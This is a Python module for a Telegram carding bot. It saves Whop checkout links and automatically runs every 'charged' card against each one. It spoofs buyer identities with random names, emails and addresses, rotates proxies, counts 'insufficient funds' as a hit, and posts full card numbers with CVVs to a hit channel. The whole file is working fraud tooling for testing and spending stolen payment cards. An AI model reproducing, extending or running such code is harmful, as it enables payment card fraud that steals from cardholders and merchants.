"""Whitter — saved Whop checkout links + auto-hitter for charged cards.

Admin-only command:
    /whitter <whop_checkout_url>   save a checkout link (can be run many times)
    /whitter                       list every saved link
    /whitter del <url|#index>      remove one saved link
    /whitter clear                 remove every saved link

Whenever a gate reports a CHARGED card, that card is automatically run
against every saved Whop checkout link. Results are reported to the hit
channel exactly like a normal Whop hitter hit.
"""

import asyncio
import logging
import random
import time
from html import escape
from typing import Dict, List

from aiogram import types
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton

from database import (
    add_whitter_url,
    clear_whitter_urls,
    delete_whitter_url,
    get_whitter_urls,
    is_owner_user,
)

logger = logging.getLogger(__name__)

HIT_CHANNEL_ID = -1004360842523
BOT_LINK = "https://t.me/StarkzchkBot"

# A card is only auto-hit once per link inside this window (seconds).
AUTO_HIT_COOLDOWN = 900
MAX_AUTO_LINKS = 25

_bot = None
_recent: Dict[str, float] = {}
_tasks = set()
_semaphore = asyncio.Semaphore(3)


def set_bot(bot) -> None:
    """Give the module the bot instance for background hit reports."""
    global _bot
    _bot = bot


def _is_admin(user_id: int) -> bool:
    try:
        return bool(is_owner_user(user_id))
    except Exception:
        return False


def _clean_links() -> Dict[str, float]:
    """Drop expired dedupe entries."""
    now = time.time()
    for key, stamp in list(_recent.items()):
        if now - stamp > AUTO_HIT_COOLDOWN:
            _recent.pop(key, None)
    return _recent


def _valid_whop_url(url: str) -> bool:
    url = (url or "").strip()
    if not url.lower().startswith("http"):
        return False
    if "whop.com" not in url.lower():
        return False
    return len(url) <= 1000


def _format_links(urls: List[str]) -> str:
    if not urls:
        return "❌ <b>No links saved.</b>"
    lines = []
    for i, url in enumerate(urls, 1):
        lines.append(f"<code>{i}.</code> {escape(url)}")
    return "\n".join(lines)


async def whitter_command(message: types.Message):
    """Save / list / remove Whop checkout links used by the auto-hitter."""
    user_id = message.from_user.id

    if not _is_admin(user_id):
        await message.reply(
            "<tg-emoji emoji-id=\"4956612582816351459\">❌</tg-emoji> "
            "<b>You are not authorized to use this.</b>",
            parse_mode="HTML",
        )
        return

    args = (message.text or "").split()[1:]
    action = args[0].lower() if args else ""
    argument = args[1] if len(args) > 1 else ""

    # ── /whitter clear ────────────────────────────────────────────────────
    if action in ("clear", "off", "reset", "removeall"):
        removed = await asyncio.to_thread(clear_whitter_urls)
        await message.reply(
            f"🗑 <b>WHITTER CLEARED</b>\n\nRemoved links: <code>{removed}</code>",
            parse_mode="HTML",
        )
        return

    # ── /whitter del <url|#index> ─────────────────────────────────────────
    if action in ("del", "delete", "rm", "remove"):
        if not argument:
            await message.reply(
                "❌ <b>Usage:</b> <code>/whitter del <url|#index></code>",
                parse_mode="HTML",
            )
            return

        urls = await asyncio.to_thread(get_whitter_urls)
        target = argument
        if argument.startswith("#"):
            try:
                idx = int(argument[1:])
            except ValueError:
                idx = -1
            if 1 <= idx <= len(urls):
                target = urls[idx - 1]
            else:
                await message.reply("❌ <b>Invalid index.</b>", parse_mode="HTML")
                return

        deleted = await asyncio.to_thread(delete_whitter_url, target)
        await message.reply(
            ("🗑 <b>LINK REMOVED</b>" if deleted else "❌ <b>Link not found.</b>")
            + f"\n\n<code>{escape(target)}</code>",
            parse_mode="HTML",
        )
        return

    # ── /whitter  (list) ──────────────────────────────────────────────────
    if not args:
        urls = await asyncio.to_thread(get_whitter_urls)
        await message.reply(
            "<b><a href=\"https://t.me/btcbuoy\">[⌭]</a> WHITTER LINKS</b>\n"
            "━━━━━━━━━━━\n"
            f"{_format_links(urls)}\n"
            "━━━━━━━━━━━\n"
            f"<b>Total ➵</b> <code>{len(urls)}</code>\n"
            "<b>Add ➵</b> <code>/whitter <whop_checkout_url></code>\n"
            "<b>Remove ➵</b> <code>/whitter del <#index></code>\n"
            "<b>Clear ➵</b> <code>/whitter clear</code>",
            parse_mode="HTML",
        )
        return

    # ── /whitter <url> ────────────────────────────────────────────────────
    url = args[0].strip()
    if not _valid_whop_url(url):
        await message.reply(
            "<tg-emoji emoji-id=\"4956612582816351459\">❌</tg-emoji> "
            "<b>Invalid Whop link.</b>\n\n"
            "Example: <code>/whitter https://whop.com/checkout/plan?a=xxx</code>",
            parse_mode="HTML",
        )
        return

    existing = await asyncio.to_thread(get_whitter_urls)
    if len(existing) >= MAX_AUTO_LINKS and url not in existing:
        await message.reply(
            f"❌ <b>Too many links</b> (max {MAX_AUTO_LINKS}).",
            parse_mode="HTML",
        )
        return

    added = await asyncio.to_thread(add_whitter_url, url, user_id)
    if added:
        await message.reply(
            "<b><a href=\"https://t.me/btcbuoy\">[⌭]</a> WHITTER SAVED ✅</b>\n"
            "━━━━━━━━━━━\n"
            f"<code>{escape(url)}</code>\n"
            "━━━━━━━━━━━\n"
            f"<b>Total links ➵</b> <code>{len(existing) + 1}</code>\n"
            "<b>Every charged card will now be hit on this link automatically.</b>",
            parse_mode="HTML",
        )
    else:
        await message.reply(
            "ℹ️ <b>Link already saved.</b>\n\n"
            f"<code>{escape(url)}</code>",
            parse_mode="HTML",
        )


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# AUTO HITTER — run charged cards on every saved link
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


async def _hit_one_link(url: str, card: str, gate: str) -> None:
    """Run a single charged card against one saved Whop link."""
    from autohitters.whop import (
        PROXIES,
        process_whop,
        random_address,
        random_email,
        random_name,
    )

    parts = card.split("|")
    if len(parts) < 4:
        return

    cc_data = {
        "number": parts[0].strip(),
        "month": parts[1].strip().zfill(2),
        "year": parts[2].strip(),
        "cvv": parts[3].strip(),
        "email": random_email(),
        "name": random_name(),
        **random_address(),
    }

    proxy = random.choice(PROXIES) if PROXIES else ""
    started = time.time()

    try:
        async with _semaphore:
            result = await process_whop(url, cc_data, proxy)
    except Exception as e:
        logger.error(f"[WHITTER] hit failed for {url}: {e}")
        return

    if not result:
        return

    success = bool(result.get("success"))
    error = result.get("error") or {}
    decline_code = str(error.get("decline_code", "")).lower()
    decline_message = str(result.get("decline_message") or error.get("message") or "")
    amount = result.get("checkout_amount") or 0
    currency = result.get("checkout_currency") or "USD"

    is_hit = success or "insufficient" in decline_code or "insufficient" in decline_message.lower()

    logger.info(
        f"[WHITTER] {card} | {url[:60]} | "
        f"{'HIT' if is_hit else 'DECLINED'} | {decline_message[:80]} | "
        f"{round(time.time() - started, 2)}s"
    )

    if not is_hit:
        return

    try:
        amount_display = f"{float(amount):.2f} {currency}"
    except Exception:
        amount_display = f"{amount} {currency}"

    display = "Payment Successful" if success else "Insufficient Funds"

    if _bot is None:
        return

    try:
        from gates.caption import build_log_caption
        from live_emoji import dev_badge

        caption = build_log_caption(
            state="charged",
            gate=f"Whop Auto | {gate or 'CHARGE'} | {amount_display}",
            raw=display,
            user="Auto Whitter",
        )
        caption += f"\n<code>{escape(card)}</code>\n{dev_badge()}"

        reply_markup = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="𝐋𝐀𝐍𝐗𝐎 𝐂𝐇𝐊", url=BOT_LINK, style="primary",
                                  icon_custom_emoji_id="4958869558065627840")]
        ])

        await _bot.send_message(
            chat_id=HIT_CHANNEL_ID,
            text=caption,
            parse_mode="HTML",
            reply_markup=reply_markup,
            disable_web_page_preview=True,
        )
    except Exception as e:
        logger.error(f"[WHITTER] failed to report hit: {e}")


async def trigger_whop_auto_hit(card: str, gate: str = "", state: str = "") -> None:
    """Fire the saved Whop links for a charged card (safe to call anywhere)."""
    try:
        if isinstance(state, bool):
            charged = state
        elif state:
            charged = str(state).strip().lower() == "charged"
        else:
            charged = True

        if not charged:
            return

        card = (card or "").strip()
        if not card or "|" not in card:
            return

        urls = await asyncio.to_thread(get_whitter_urls)
        if not urls:
            return

        now = time.time()
        recent = _clean_links()

        targets = []
        for url in urls:
            key = f"{card}|{url}"
            if now - recent.get(key, 0) < AUTO_HIT_COOLDOWN:
                continue
            recent[key] = now
            targets.append(url)

        for url in targets:
            task = asyncio.create_task(_hit_one_link(url, card, gate))
            _tasks.add(task)
            task.add_done_callback(_tasks.discard)
    except Exception as e:
        logger.error(f"[WHITTER] trigger failed: {e}")
